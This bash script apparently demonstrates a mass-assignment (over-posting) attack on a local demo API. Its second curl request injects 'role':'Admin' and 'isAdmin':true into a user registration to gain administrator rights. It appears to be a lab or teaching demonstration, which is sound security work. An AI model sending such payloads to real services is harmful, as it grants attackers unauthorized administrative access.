#!/usr/bin/env bash
echo "=== Mass Assignment (Over-Posting) Attack ==="
echo ""

echo "--- Step 1: Normal user registration ---"
curl -s -X POST http://localhost:5000/api/users \
  -H "Content-Type: application/json" \
  -d '{"name":"Bob","email":"bob@example.com"}' | jq .

echo ""
echo "--- Step 2: Malicious registration — injecting Role and IsAdmin ---"
curl -s -X POST http://localhost:5000/api/users \
  -H "Content-Type: application/json" \
  -d '{"name":"Mallory","email":"mal@evil.com","role":"Admin","isAdmin":true}' | jq .

echo ""
echo "--- Step 3: List all users (notice Mallory is Admin) ---"
curl -s http://localhost:5000/api/users | jq .
